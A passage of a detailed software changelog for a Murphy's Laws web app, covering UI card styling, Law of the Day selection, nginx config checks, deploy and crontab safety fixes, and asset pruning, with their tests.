  so 3 columns at 1440 px, 2 at 768 px and 1 at 375 px; the page is 5,776 px tall at 1440 px); the featured row is a
  grid that fills its row and is two columns on a phone. Nothing is underlined at rest. The card is the link and the
  cue is the card itself: on hover and on keyboard focus the title is underlined, the border and the count take the
  link colour and the arrow moves one step (not with `prefers-reduced-motion`, which also removes the card's transitions); a pressed card dims rather than moves, as DESIGN.md asks; the focus outline is the existing
  3 px ring, in the light link colour in dark mode (the blue ring was about 2.7:1 against the dark page). The arrow is always
  visible, so touch visitors, who never hover, can see the card opens. The count is no longer preceded by a list icon.
  The footer sits at the bottom of every card, so counts line up across a row, and the description is clamped to three
  lines by CSS only (the JavaScript cut at 147 characters is gone; the full text stays in the page). The card and the
  groups are rendered by one module, `web/src/utils/category-cards.ts`, used by the app and by the static build, so the
  pre-rendered `/categories` now has the same heading, intro, groups, descriptions (the API's, instead of "Explore N
  laws in this category."), counts and arrow as the app, `[^1]` footnote markers stripped from the titles, and the
  display-name overrides applied; `fetchAllCategories` keeps the description. A search that finds nothing now says
  "No categories match" instead of "Categories are being loaded". The `theme.css` selectors are scoped to their theme
  and contrast blocks. No other page uses these classes (checked), so `/category/*`, the home page and the browse
  page are unchanged. Content note: all 55 category descriptions are longer than 150 characters, so every card shows a
  clamped description. New tests: `category-cards.test.ts`, the categories view and static-build tests, an axe run of
  `/categories` in both themes and `e2e/categories-cards.spec.ts` (nothing underlined at rest, title underlined on
  hover, focus outline, stacked clusters and equal card heights). The text helper of the static-build test reads the page with `DOMParser` instead of stripping tags with a regular
  expression (CodeQL `js/incomplete-multi-character-sanitization`). The space between the clusters is a margin (`.category-cluster + .category-cluster`, `var(--space-12)`) and not a flex
  `gap`, which the Kindle browser ignores (DESIGN.md, Kindle browser baseline): the wrapper is no longer a flex column, and
  the e2e test checks the 48 px as a margin. The card footer is a flex row without `gap`, and the card grids use grid
  `gap`, which the contract does not list as unsupported. Web bumped to `3.4.126`; root to `2.6.255`.
- The "Corollary of" banner on a corollary's law page now sits below the law card and above the "In context" section
  (issue #345); it used to sit above the card, under the breadcrumb. A parent law's Corollaries section was already in
  that place, so both pieces now follow the same order: card, then corollary pieces, then context. The order is set in
  `law-detail.html` for the app and in `buildStaticLawDetailContent` for the prerendered page (`ssg.ts`), and both
  render through `renderParentBanner`, so a direct visit does not jump when the app takes over. The banner's bottom
  margin is `var(--space-12)`, the 3rem the cards and the Corollaries list use, so the card, the banner and the context
  are 48 px apart (it was 16 px, as the gap to the card below). The prerendered law card also gets `mb-12`, as the app's
  card has: without it the prerendered card touched the banner, the Corollaries list and the context, and the page grew
  48 px at each of those joins when the app replaced it (measured: card to Corollaries list 0 px prerendered, 48 px in
  the app; now 48 px in both). `DESIGN.md` describes the new place. Tests: `law-detail-corollaries.test.ts` pins the
  order card, banner, context for a corollary and card, Corollaries, context for a parent, `ssg.test.ts` pins the same
  order and the card margin in the prerendered HTML, and `e2e/corollaries.spec.ts` checks the banner's position in a
  browser. Checked in a browser on a corollary, a parent and a plain law, light and dark, at 1280 px and 375 px wide.
  Web bumped to `3.4.123`; root to `2.6.252`.
- A corollary can no longer be the Law of the Day (issue #344). `LawService.selectLawOfTheDay` is the only place the
  pick is made (the 00:00 UTC cron script `select-law-of-day.ts` and the API's first request of the day, which also serves
  the email, push, embed and feed, all call it; the web page, the apps, the CLI and the MCP server only read
  `/api/v1/law-of-day`), and both of its queries, the one-year candidate query and the fallback that ignores the year
  when every law was featured, now leave out corollaries, using the same rule as the corollary filter of the law list
  and the related laws (`EXCLUDE_PUBLISHED_COROLLARIES`: a `COROLLARY_OF` row whose parent is published; a corollary of
  an unpublished law still shows as an ordinary law on its page and stays eligible). Under the one-level rule an excluded
  corollary always has a published parent that is not a corollary, so nothing is left to pick only when no law is
  published, which is unchanged: the service returns null, the job logs an error and exits 1, the API answers 404. A pick
  already recorded for the day is not re-examined and no data is changed, so a corollary recorded before this fix stays
  that day's law until the next UTC day. `law-of-the-day-selection.test.ts` and `select-law-of-day.test.ts` gain a
  `law_relations` table and tests (a corollary with the most votes is skipped, also in the fallback, other relations and
  children of unpublished parents stay eligible, a recorded pick is left alone, a cron run against a real database);
  four of them fail on the previous code. The service test file no longer depends on the date it runs on: its day is
  today's UTC date as SQLite reads it (the one-year rule is evaluated on SQLite's clock, which no fake timer reaches)
  and every history date is counted back from that day, where the old `daysAgo` dates came from `Date.now()` and
  collided with a fixed day, so the file would have failed from the first UTC midnight after it was written. Run with
  the JavaScript and SQLite clocks both moved forward by 1, 2 and 400 days it passes; the old file fails at 1 day.
  `shared/docs/DEPLOYMENT.md` says so. Backend bumped to `2.3.95`; root to
  `2.6.251`.
- The deploy workflow was rejected by GitHub ("workflow file issue": the runs for the nginx guard commits ended in failure
  with no job, so no deploy could start). The `script` of the "Deploy and restart services" step contains
  `${{ secrets[...] }}` expressions, so GitHub compiles the whole script into one expression, and an expression may be at
  most 21,000 characters; the script had grown from 19,162 to 21,292 characters with the nginx guard and its comments
  (actionlint does not know the limit). The comments of the script are shortened (the nginx guard, the reload, the
  `select-law-of-day.mjs` exclusion and the asset retention), with no change to any command, to 19,765 characters. A
  new test in `scripts/deploy-workflow.test.ts` fails when any workflow string that contains `${{` is longer than 20,000
  characters, with a message that explains the limit; it fails on the previous `deploy.yml` (21,292) and the largest
  other such string is 645 characters. The long reasoning of the guard stays in `shared/docs/DEPLOYMENT.md`. Root
  bumped to `2.6.250`.
- A bad `nginx.conf` can no longer be half-deployed. (1) CI: a new `nginx config` job in `lockfile-sync.yml` (a `needs`
  of the required `lockfile-sync` gate, whose name and the names of the other jobs are unchanged, so a failing nginx
  check fails that check) runs `scripts/check-nginx-config.sh` in an `ubuntu:24.04` container, the server's
  distribution, with the distribution nginx 1.24.0 and `libnginx-mod-http-brotli-static`: the file is installed as
  `sites-available/murphys-laws`, enabled through `sites-enabled` with the default site removed, next to throwaway
  stand-ins for the certificate, the key, the Diffie-Hellman parameters (the RFC 7919 group Certbot ships) and Certbot's
  `options-ssl-nginx.conf`, and `nginx -t` runs on it. The package install retries three times with a timeout on each
  `apt-get` call (the apt calls take at most 7 minutes, as in the `bc` step), finishes an interrupted `dpkg` before each
  try (a timeout can kill `apt-get` mid-unpack) and fails the job with the exit status when it never succeeds. The
  script refuses to run where a certificate or the site file already exists, so it cannot replace the real ones on a
  server. Run against the real `nginx.conf` in the container it passes; with an unknown directive added it fails with
  `unknown directive "brotli_nonexistent"`, with an unterminated block with `unexpected end of file, expecting "}"`, and
  with the brotli package missing the script says so, while a plain `nginx -t` on the same file fails with `unknown
  directive "brotli_static"` (the job installs the package itself, so it does not say whether the production server has
  it). (2) The GitHub Actions deploy installed `nginx.conf` and ran `nginx -t` only after `rsync --delete` had replaced
  `web/dist`, the backend, the scripts, the database schema and migrations and the config and after the asset pruning,
  so a rejected file left the new frontend next to the old backend until the next deploy. It now copies the uploaded
  `nginx.conf` into `sites-available` and runs `nginx -t` before the first `rsync`, with the restore-on-rejection and
  `exit` behaviour unchanged (the previous site file is put back, or the new one removed on a server that had none, and
  the deploy fails with the nginx message), so nothing on the live tree changes when nginx says no. Only the reload
  stays late: it still comes after the rsyncs, the installs and the pruning, so nginx does not serve the new
  configuration next to the old web build. Until the reload the previous site file is kept, and an exit trap puts it
  back if a sync, an install or the reload fails, so on any failure the script can see the new file does not wait on
  disk for an unrelated reload (Certbot renewal, a package upgrade, a reboot) to load it next to a half-copied release;
  after a successful reload the backup is removed (a removal that fails only warns) and a later failure leaves the site
  file alone. (3) `npm run deploy` ran `cp && nginx -t && reload` with no restore, after the other syncs, so a rejected
  file stayed in `sites-available` for the next reload or restart to fail on. It now uploads `nginx.conf` as
  `nginx.conf.next`, and one `ssh` command backs up the site file, installs the upload, runs `nginx -t` and on rejection
  restores the previous file (or removes the new one), deletes the upload and fails, before the first sync. On
  acceptance the backup stays; a failure of a sync or of the reload restores the previous file by a second `ssh`
  command, and after the reload the upload becomes the repository copy `nginx.conf` and the backup is removed (a failure
  of that last step only warns). The reload comes after the syncs. Tests: `scripts/lockfile-sync-workflow.test.ts` pins
  the new job (container, order of steps, retries and bounds for both apt steps, the gate matrix now over three results,
  125 combinations); `scripts/check-nginx-config.test.ts` runs the script with stand-ins for nginx and openssl;
  `scripts/deploy-workflow.test.ts` runs the whole part of the deploy step that precedes the root section with a
  recording `sudo` and pins that nothing on the live tree is replaced before `nginx -t`, that a rejection replaces and
  reloads nothing, and (against the old order) that the check would notice; `scripts/deploy-script-nginx.test.ts` runs
  `npm run deploy` itself with stand-ins for `npm`, `rsync`, `ssh`, `tsx` and, on the server side, `sudo` (which stands
  in for `nginx` and `systemctl` too), run by `sh`, so the quoting chain of the remote commands is the real one; both
  deploy paths are also tested for a failure after nginx accepted the file (a sync, the reload) and after the reload.
  `shared/docs/DEPLOYMENT.md` ("A rejected nginx configuration") and `shared/docs/DISASTER-RECOVERY.md` describe it.
  Backend bumped to `2.3.94` (`backend/scripts/deploy.ts`); root to `2.6.249`.
- `analyze-resource-peaks.sh` now checks its window and reads every month file the window touches. The review of the
  earlier month-boundary fix found six older faults, all fixed here. (1) The 30-day cutoff was read from `date` inside
  `awk` and never checked: when `date` failed or printed nothing the cutoff was empty, every row passed the filter and
  the script reported an unbounded window as "Last 30 days". Now the time is read once (`date +%s`), the cutoff and the
  months are formatted from that one instant and checked (a UTC `YYYY-MM-DDTHH:MM:SSZ` cutoff, `YYYY-MM` months), all
  before anything is printed; if `date` cannot give them the script prints `Error: could not work out the start of the
  N-day window` (or `...the months of the N-day window`) on stderr, prints nothing on stdout (so the JSON caller never
  parses half a document) and exits 1. The cutoff and the first month are one instant, which they were not before (the
  month was found with a local `date -d "-N days"`, which keeps the wall-clock time and so lands an hour off the exact
  cutoff when daylight saving time changes inside the window); the time is read with GNU `date -d @<seconds>` or BSD
  `date -r <seconds>`, and under `LC_ALL=C`, so the comparisons of timestamps and months are byte-wise whatever the
  locale of the shell (cron and a login shell differ). (2) The days
  argument is validated: a whole number from 1 to 365, otherwise a usage error (exit 2) on stderr. `-5` and `abc` used
  to be ignored, `0` gave an empty window, `99999999999999999999` an empty cutoff, and `366` was accepted (the limit is
  new). Leading zeros are decimal (`030` is 30). An argument the script does not know is a usage error too (it was
  ignored), as are days given twice (the last one used to win silently), a `--format` other than `text` or `json` and a
  role (`--role` or `METRICS_ROLE`) that does not start with a letter or a digit and go on with letters, digits, `-` or
  `_`, because it goes into the file names. (3) It read only the files of two months, the current and the previous
  one, whatever the window: a window longer than the previous month's reach (above 31 days, or early in a month: 30
  days from Mar 1 or 2 start on Jan 30 or 31) silently left rows out. It now reads the file of every month from the
  local month of the cutoff to the current one (at most 13 for 365 days), each once, with the same local-month file
  names as `performance-tracker.sh`, the legacy `metrics-YYYY-MM.csv` names only for the `main-app` role and the `n8n`
  role's own files only; a month without a file is skipped. The next month is stepped from the month's number, never
  by adding a month to a date. (4) A trailing `--format` or `--role` with no value made the argument loop spin forever
  (`shift 2` with one argument left shifts nothing); it is now a usage error with exit status 2. (5) A metric that no
  row had a reading for was printed blank (`"value":" MB","timestamp":""`; `Min MemAvailable MB` was already left
  out): the peaks started as unset variables, which compare as 0, so a metric that is 0 in every row (the swap,
  usually) was never recorded yet was still printed, and a blank CPU reading with a blank load became a CPU of 0 %. A
  peak is now recorded from the first reading, so the swap shows `0 MB` with its timestamp (the daily report's `PEAK
  RESOURCE USAGE` section showed a blank swap row until now), and an empty, negative or non-numeric cell, a column the
  header lacks or a row shorter than the header is a missing reading, never a 0. A metric with no reading at all is
  left out of `metrics` in the JSON and named in a new `missingMetrics` array (present only when something is
  missing; `mapPeakSection` in `render-daily-report.ts` reads `metrics` and `sampleCount` and ignores it, so the
  daily report leaves such a metric out, and a `null` value would have made its `.replace` throw), and is a row `n/a`
  with the timestamp `-` in the text table. Rows whose first field is not a UTC timestamp are not counted, and a CRLF
  line ending no longer sticks to the last column. For data with a positive peak in every metric the JSON is byte for
  byte what it was. (6) The file list was an unquoted string, so a metrics directory with a space in its path broke;
  it is an array now, quoted at every use, and the script uses no `mapfile` and no associative arrays, so it runs under
  the bash 3.2 of macOS and the bash of the server. Failures no longer leave half an output: awk's result is held
  until awk has succeeded and the banner is printed after it, a file that exists but cannot be read is an error that
  names it, and "Metrics directory ... not found" and
  "No metrics files found ..." (which now names the months) go to stderr, where the daily report logs a failed run
  (they were on stdout), still with exit 1. Callers checked: the daily report runs `--format json --role main-app` on
  the 15th and reads `sampleCount` and `metrics`; the deploy only copies the script; `cost-optimization-report.sh`
  does not call it. `analyze-resource-peaks-month-boundary.test.ts` gained tests for each point (the stand-in `date`
  now formats an epoch, and can fail, print nothing, print garbage, lack `-d` and `-r`, work for the cutoff only or
  give a first month that cannot be walked; the runs have a time limit so a loop that never ends fails instead of
  hanging) and runs the window against the real `date` of the machine in three zones and a zone with daylight saving
  time against the stand-in. Each fix was reverted in turn and the tests of its point failed, except for `LC_ALL=C`
  (no test sets a locale) and two guards that change no result (the early exit on a first month after the current one, which the 14-month limit gives the same
  error for, and the load test before the CPU fallback, which the peak tracker's own skip of negative readings makes
  redundant). Backend bumped to `2.3.93`; root to `2.6.248`.
- The iOS app version is now the same in every file that records it, and a check keeps it so. It was written in three
  places that had drifted: `ios/project.yml` and `ios/MurphysLaws/Info.plist` said `1.2.14 (30)`, but the committed
  `ios/MurphysLaws.xcodeproj/project.pbxproj` (which a local Xcode build uses; the iOS CI regenerates it from
  `project.yml` with XcodeGen) still said `1.2.4 (20)` in both its Debug and Release configurations (the project-level
  `MARKETING_VERSION` and `CURRENT_PROJECT_VERSION`, which the app and both test targets inherit; no target sets its
  own). Nobody noticed because `npm run check:versions` only checked that a change bumped `Info.plist` and
  `project.yml`, never that the files agree. The project file now says `1.2.14 (30)`, edited in those four lines only:
  regenerating it with XcodeGen was tried and not used, because it also rewrites unrelated parts of the file (it drops
  the entries of the generated, gitignored `DesignSystem/Tokens.swift` and adds `cranes-law.md`). The iOS version is
  not bumped: a change to the project file alone does not call for an iOS bump under `check:versions`, because the
  project file is one of the version files, not a trigger. `npm run check:versions` (and so the pre-commit hook) now
  also fails when `MARKETING_VERSION` / `CURRENT_PROJECT_VERSION` in `project.yml`, `CFBundleShortVersionString` /
  `CFBundleVersion` in `Info.plist` and every `MARKETING_VERSION` / `CURRENT_PROJECT_VERSION` in `project.pbxproj` are
  not all the same, naming the values each file has. It fails, and does not skip, when one of the three files cannot
  be read, has no version, has a version line it cannot read (rather than dropping that line from the comparison) or
  has fewer than two of each version (the Debug and Release configurations). Tests in `scripts/check-version-bumps.test.ts` cover agreement,
  each kind of drift, the unreadable and unparseable cases and the command's exit status on a staged scratch
  repository, and run the same check on the files of the repository, so `npm run test:scripts` (which CI runs) catches
  a drift that a commit made without the hook would bring in. Root bumped to `2.6.247`.
- nginx now serves the precompressed brotli copies of the hashed assets (`brotli_static on;` in the `/assets/` location,
  next to `gzip_static on;`). A client that sends `Accept-Encoding: br` gets the `.br` file the build already writes
  next to each `.js`, `.css` and `.svg` file (measured on a build of the web app: the main bundle, 429 KB raw, is
  108 KB instead of 131 KB as the `.gz` file; the three JavaScript bundles and the stylesheet together go from 360 KB
  to 294 KB), gzip-only clients still get the `.gz` file and the rest the plain file. There is no dynamic brotli: every
  other response keeps gzip. The directive needs the `libnginx-mod-http-brotli-static` package (Ubuntu 24.04 universe,
  `1.0.0~rc-5build1`, for the distribution's nginx 1.24), which was installed on the production server on 2026-11-13
  (`/etc/nginx/modules-enabled/50-mod-http-brotli-static.conf` is in place and `nginx -t` passes), so this release can
  be deployed; the filter package is not needed and not installed. A new droplet gets the package with nginx
  (`DISASTER-RECOVERY.md`), and the module must stay installed until a release that removes `brotli_static` is
  deployed (`DEPLOYMENT.md`, section "Brotli for the precompressed assets", has the install, verification and
  rollback order). Checked in an `ubuntu:24.04` container with nginx 1.24.0, the package above and this `nginx.conf`:
  a browser's `Accept-Encoding` gets `content-encoding: br` with a body that decodes to the original, `gzip` gets the
  `.gz` file, no header gets the plain file, each with one `Cache-Control` and `Vary: Accept-Encoding` (from
  `gzip_vary on;`, which must stay), a script outside `/assets/` is never sent as br, and without the module
  `nginx -t` fails with `unknown directive "brotli_static"`. The nginx test requires exactly the one brotli directive,
  in the hashed-assets location, `gzip_vary on;` at the server level and the module in the disaster-recovery install
  line. Web bumped to `3.4.122`; root to `2.6.246`.
- The web build is deterministic: one commit builds one set of bundle file names. The Sentry release name was
  `murphys-laws-web@<Date.now()>`, and the Sentry plugin (which runs in the deploy build, where `SENTRY_UPLOAD` is
  set) compiles it into the entry chunk, so every deploy build gave `index-*.js` and `index-legacy-*.js` (and with
  them every prerendered page and `sw.js`) a new hash even when the same commit was built again (a re-run, a rollback
  and redeploy): returning visitors re-downloaded the bundle, `dist/assets` grew by two files per build and the
  service worker was replaced each time. The release is now one string resolved once (`web/scripts/app-release.ts`):
  `VITE_APP_VERSION` (the commit SHA, set from `github.sha` in the deploy and the web CI builds; read from the
  environment of the shell or the job, not from `web/.env`), else `git rev-parse HEAD`, else `<package version>-dev`
  (with a warning; a build with `SENTRY_UPLOAD` set refuses it), never the clock. A `VITE_APP_VERSION` that is not a
  valid Sentry release name stops the build. The release is passed both to the Sentry plugin (source map upload) and,
  through `define`, to `Sentry.init({ release })`, so the browser and the uploaded maps are given the same name (a
  deploy that has `SENTRY_UPLOAD` set but lacks a Sentry credential skips the plugin, as before, and uploads
  nothing). Two builds of the same commit are byte-identical in `dist/`, with and without the Sentry plugin
  (JavaScript, CSS, legacy bundle, polyfills, `sw.js`, HTML, `.gz` and `.br`); a new commit (or a source change) moves
  only the entry chunks (and `sw.js` and the pages that reference them), because the commit SHA is part of the entry
  chunk; the polyfills and the stylesheet keep their names until they change. Sentry's Releases list now shows the
  40-character commit SHA instead of `murphys-laws-web@<timestamp>` (on a pull request, `github.sha` is the merge
  commit, which only matters to builds that do not upload). Tests pin the release resolution, that the release the
  Sentry plugin is given is the one compiled into the bundle, that the build files read no clock, random number or
  host name and that every web build step of the workflows is given the commit. `sw.js` is still a hash of the whole
  build output, so it changes when the prerendered pages change with the database (an existing test pins that); it no
  longer changes on its own.
  Web bumped to `3.4.121`; root to `2.6.245`.
- The Law of the Day is picked at 00:00 UTC by a scheduled job again, instead of by the first request of the day. The
  nightly job had never run: its `>> logs/law-of-day.log` redirect pointed at `/root/murphys-laws/logs`, which the
  deploy's cleanup of old root-level files (`rm -rf ... logs`) deletes on every release, so the shell failed before
  `node` started (cron logged the start every night), and the first request to `/api/v1/law-of-day` after midnight
  picked the law instead: of the 12 picks from Nov 1 to Nov 12, none came before 00:03 UTC and 10 fell between
  00:22 and 00:26. Behind it, the server kept running a Feb 22 copy of `select-law-of-day.mjs`, because the upload to
  the staging directory never deletes and each deploy synced that copy back. Now:
  the schedule is a file in the repository, `backend/config/cron.d/murphys-laws-law-of-day`, that every deploy
  (`deploy.yml` and `npm run deploy`) installs to `/etc/cron.d` through `backend/scripts/install-law-of-day-cron.sh`,
  after the dependencies are installed and the migrations ran. The script is idempotent, replaces the file in one
  step (a dot-named temporary file in `/etc/cron.d`, which cron ignores, then a rename; mode 644, owned by root; a hand
  edit is overwritten), creates `backend/logs` (the job's log is `backend/logs/law-of-day.log`, in a directory the
  deploy keeps), and removes the old `select-law-of-day.mjs` line from root's crontab so the job cannot run twice, and
  the old `.mjs` itself, but only after the new job is installed and the old line is gone: both deploy paths keep rsync
  from deleting the old script (`--exclude`, which also keeps the stale staging copy from being copied back), so a
  refused install, or an old line that could not be removed, leaves the line and the file it runs as they were. The job runs the node that the deploy runs with, not a fixed
  `/usr/bin/node`: both paths pass it as `LAW_OF_DAY_NODE_BIN` (`deploy.yml`: the nvm node on the PATH of the root
  part of the script; `npm run deploy`: the nvm node on the server, not `process.execPath`, which is the node of the
  machine running the deploy) and the installer writes that absolute path into the job's command in place of
  `/usr/bin/node` (the default when none is given), so a Node upgrade is picked up by the next deploy; the path must be
  plain characters (an empty one, from a deploy that could not find its node, is refused, not replaced by the default),
  and the written file is checked (final newline, no `%` outside the comments, the node on the script in a line that
  is not a comment) before it replaces anything. The installer is run with stdin closed. It refuses to install, before changing anything, a
  job that could not start: no schedule file, `select-law-of-day.ts`, `backend/node_modules/tsx`, `.nvmrc` or
  `crontab`, or a node (the one the job runs) that is missing, cannot report its version, is not the major
  version of `.nvmrc` or cannot load `better-sqlite3`. The crontab edit follows the rule of the
  scanner cleanup above (including its warning when `crontab -l` prints something): root's crontab is read into a variable and written back only from a successful read, only
  when the old line was there and only when something other than blank lines remains, so it is never emptied (an old
  line that is the only entry stays, with a warning); every other failure leaves it as it was and only prints a
  `WARNING:` line. Both deploy paths treat a failed install as a warning and go on with the release, since the API
  picks the law on the first request of the day when the job is not installed; in `deploy.yml` the install step sits
  after the crontab cleanup and before the PM2 restart (outside the "testing nginx and reloading" step), in
  `npm run deploy` after the migrations and before the restart. The file sets `CRON_TZ=UTC`, which cronie honors and
  the Debian and Ubuntu cron package does not document, so the installer warns when the server's time zone is not UTC
  (the pick is for the current UTC day whenever the job runs, but a run before 00:00 UTC no longer picks ahead of the
  first visitor). The cron command is grouped in braces so that a failing `cd` is logged too. The job runs `select-law-of-day.ts` through the
  `tsx` that PM2 uses for the API. The script no longer carries its own copy of the pick logic through the `sqlite3`
  command line: it calls the new `LawService.selectLawOfTheDay`, which `getLawOfTheDay` now uses too, with the same
  query as before (highest-voted law not featured in the last 365 days, alphabetical tiebreak, any published law when
  all were featured). The check and the insert run in one `BEGIN IMMEDIATE` transaction that takes SQLite's write
  lock first (the 5 s busy timeout covers a wait), so when the job and a request meet at midnight, or two jobs start
  together, exactly one picks and the others use that pick; the replacement pick for a law unpublished during the day
  is kept. Every run logs one timestamped result line (picked, already picked, or an error with a non-zero exit), after the
  database service's own untimestamped connection line, and the database is opened the way the API does
  (`resolveDatabasePath`, so a missing file is an error instead of a new, empty one). Tests
  cover the pick with two real connections to one database file (the lock, and finding the other process's pick), the
  tiebreak, the script, the exact cron command run through `sh -c` against a real database (twice in a row, and three
  at the same moment), the installer (crontab with and without the old line, only the old line, no crontab, every
  failing step, the checks of tsx, `.nvmrc` and Node, the node written into the job and the paths refused, the time
  zone, mode and temporary files of the cron file), the schedule file, a pick that waits for a held write lock, and both
  deploy paths, including the real scripts rsync and the install step of the deploy script run with an installer that
  fails. The documented daily email and notification jobs wrote to `../logs` (the same missing directory); their docs
  now use `backend/logs`, but they are still not installed on the server and stay that way until SMTP and the VAPID
  keys are set. Backend bumped to `2.3.92`; root to `2.6.244`.
- The deploy can no longer empty root's crontab, and the asset pruning gets more time. The deploy step that removes the
  retired standalone vulnerability scanner cron job ran
  `sudo crontab -l | grep -v vulnerability-scanner.sh | sudo crontab - || true`: when `crontab -l` failed for any reason
  other than "no crontab for root" (permissions, an I/O error, a transient failure), `grep` printed nothing and
  `crontab -` replaced the whole crontab with an empty one, which would delete every scheduled job on the server
  (backup, daily report, health monitor, performance tracker, Law of the Day selection), and nothing reported it
  (`|| true` also hid a failed write). `grep -v` also exits 1 when it filters out every line, which nothing reported
  either, and the empty result was written anyway. The step now reads the crontab into a variable and writes it back
  only from a successful read, only when a scanner line was actually there, and only when something other than blank
  lines remains: an empty or blank result is never written, so a crontab whose only entry is the scanner line is left
  as it is. "No crontab for root" is left alone (a line that `sudo` prints first does not hide it, and `LC_ALL=C`
  keeps the message recognizable). The cleanup is housekeeping and must never block a release (a failure after the
  migrations and before the PM2 restart would leave the old API running against the new schema), so every problem
  only prints a plain `WARNING:` line and the deploy goes on, and the step never calls `exit`: any other failed read,
  a `grep` that errors (exit 2) in any of the three searches, a temporary file that cannot be created, a failed write
  and a crontab whose only entry is the scanner line all leave the crontab as it was (`crontab -` replaces it
  atomically), and a temporary file that cannot be removed only warns. Other lines are kept byte for byte (a rewrite drops trailing blank lines and adds a missing final
  newline). Text that `crontab -l` prints to stderr on success never reaches the crontab, and `crontab -l` reads no
  standard input, so it cannot swallow the lines of the script that `sudo bash <<'INNER'` is reading. Twenty new
  tests in `scripts/deploy-workflow.test.ts` (49 in all) cover this: eighteen run that part of the deploy script as
  written, with stand-ins for `sudo`, `crontab`, `mktemp`, `rm` and `grep`, and each failure asserts the crontab untouched,
  the warning printed and the lines after the block still running: a failed read (with a message, without one, and
  with a last line that is not "no crontab"), no crontab, one or several scanner lines, no scanner line, only the
  scanner line, an empty and a blank crontab, Windows line endings without a final newline, a 20000-line crontab,
  stderr noise, `sudo` noise, a `grep` error in each of the three searches, a failed write, a failed `mktemp` and a failed `rm`, a
  script read from standard input, and the shell options of the deploy script (`set -e` and an ERR trap, with and without
  `pipefail`); the other two check where the block sits (no `exit`, no `|| true`, no read piped into a write) and the
  pruning timeout. `shared/docs/DEPLOYMENT.md` describes the behavior.
  The asset pruning block of the same script (`timeout 90 node .../prune-stale-assets.mjs`) took about 69 seconds on
  the 1-vCPU production server in its first real run, because it parses 14 days of nginx logs. That is too close to its
  90-second limit: a timeout only warns and never fails the deploy, but it would quietly turn pruning off. The limit is
  now 180 seconds, still well inside the ten minutes that `appleboy/ssh-action` allows the whole script (its default
  `command_timeout`, which `deploy.yml` does not set). A test keeps the limit above twice the measured run and at
  most a third of the ssh action's. Root bumped to `2.6.242`.
- The home page now holds the app bundle until the Law of the Day answer has arrived. On a cold HTTP/2 connection the
  0.6 KB answer of the early request queued behind the bundle (173 KB over the wire): the answer reached the browser
  300 to 400 ms after the stylesheet (nginx's own log showed 80 to 300 ms between the request and the sent response
  while Node took 5 to 8 ms), so the law, the largest contentful paint, painted that much later than it could. The SSG
  (`holdAppEntry` in `web/scripts/ssg.ts`) turns the module script of the built `dist/index.html` into an inert
  `#app-entry` placeholder, and a separate inline ES5 block in `index.html`, before the stylesheet, starts the bundle by
  adding the module script once the early request has settled (with the law, or without it: a failed request resolves
  to null, and the app still reports the failure from `window.__earlyLawOfDay.error` as before). The hold ends at the
  latest 1000 ms after the block ran, so a slow, failed or hung API cannot keep the app from loading, and a loader that
  throws starts it at once; an add that fails leaves the later trigger a retry. The hold only decides when the bundle
  starts: the early request keeps its shared 10 s window, and the app's own fallback request gets what is left of it.
  The module is added only once parsing has ended, which is when the browser would run an ordinary deferred module
  script, because `main.ts` needs `#app`. The block starts the bundle at once when there is no early request: on a path
  other than `/` and `/index.html` (the service worker answers navigations it cannot fetch with the home page, and the
  backend builds the runtime pages of laws and categories published after the last build from `dist/index.html`, so
  those carry the placeholder too), on a legacy `/#/...` hash route, and in a browser without `fetch` or `Promise`. The
  pages the SSG builds from the shell, the 404 page and the nomodule legacy entry are unchanged, and the app still
  adopts the early answer (`consumeEarlyLawOfTheDay`), with the cache bypass after a vote untouched. The build fails if
  the shell has not exactly one such module script, and `validateHomePage` fails it when the home page lacks the
  placeholder (in the form the loader accepts) or the loader, keeps an ordinary entry script, or preloads an asset with
  a `modulepreload` link (which would fetch chunks while the bundle is held back; there is none today); its tag
  patterns read case and whitespace as a browser does, and the loader is taken only from an inline script (no `src`, no
  `type`). The loader trusts the element with the id `app-entry` as a script source only if it is a `script` of type
  `text/plain` whose `data-src` is a file name in `/assets/` ending in `.js` (no scheme, host, `..` or subdirectory), so
  injected markup that takes the id cannot make the page load a script from somewhere else. `scripts/check-web-budgets.mjs` reads the
  bundle from the placeholder. Trade-off, measured on the real network (about 142 ms RTT to production) with 4x CPU
  throttling and cold loads, comparing production's page with and without the change (medians of 14 runs per arm,
  repeated with 8 runs after the change was rebased): largest contentful paint 1112 ms to 664 ms (450 ms earlier;
  390 ms in the repeat) with no bandwidth cap, and 948 ms to 768 ms (180 ms earlier; 170 ms in the repeat) with the
  network capped at 1.6 Mbps; total blocking time unchanged (within 10 ms); but the app mounts and the bundle finishes
  later, by 185 to 245 ms with no cap and 135 to 175 ms at 1.6 Mbps, because the bundle is requested after the answer
  instead of with it. The prerendered page is readable and its links work in that window, but search, votes and the
  calculators need the bundle. Tests: `web/tests/app-entry-loader.test.ts` runs the real loader (every path above, the
  parser ordering, a throwing promise, a failing add, each kind of untrusted placeholder) and then together with the real early script (the answer, a
  failure, a hung request, other paths, a hash route, no `fetch`, one request with the vote cache bypass);
  `web/tests/ssg.test.ts` covers `holdAppEntry` and `validateHomePage`. The e2e suite covers the answer, a failed request, a 503, a hung API, an API
  slower than the cap, a route without a page of its own and an untouched other page. Web bumped to `3.4.120`; root to
  `2.6.240`.
- Built web assets no longer pile up on the server. The deploy uploads `web/dist/` into a persistent staging
  directory with no delete and mirrors that directory into the web root with `rsync --delete`, so every release left
  its hashed bundles behind (1,185 files and about 650 MB in `assets/` after nine months), and the `.gz` and `.br`
  copies the build now writes would make it grow faster. A new `backend/scripts/prune-stale-assets.mjs` runs in the
  deploy after the sync and before nginx is reloaded, on the staging copy and the web root (pruning only the web
  root would be undone by the next rsync, and pruning only staging would leave the files in the web root until the
  next release). It keeps every file whose name appears in a text file of the current build outside `assets/` (the
  prerendered pages, the manifest, `sw.js` with the precache list inside it), every file named by any kept script or
  stylesheet (imports, `__vite__mapDeps` lists, CSS `url()` references, including old files kept by another rule),
  everything modified in the last 30 days, every file the retained nginx access logs (about 14 days with the
  server's logrotate rule) show being requested successfully, and the `.gz`, `.br` and `.map` siblings of a kept
  file. It deletes only older files that none of that keeps, one named file at a time, never a directory, link or
  anything that is not a regular file. It deletes nothing when a check fails: no `index.html` or `assets/`, an
  `index.html` that names no entry script, an entry script or stylesheet it names that is missing, an unreadable
  file or access log (or one that does not look like an nginx access log, such as an `.xz` rotation), no access log
  that exists or no asset request in them (the glob passes the literal pattern when no log matches, so a missing log
  stops the run instead of switching the log rule off), fewer than five files kept, or a plan that would delete more
  than 90% of the files. A run over a big backlog that the limit would stop can be allowed by hand with
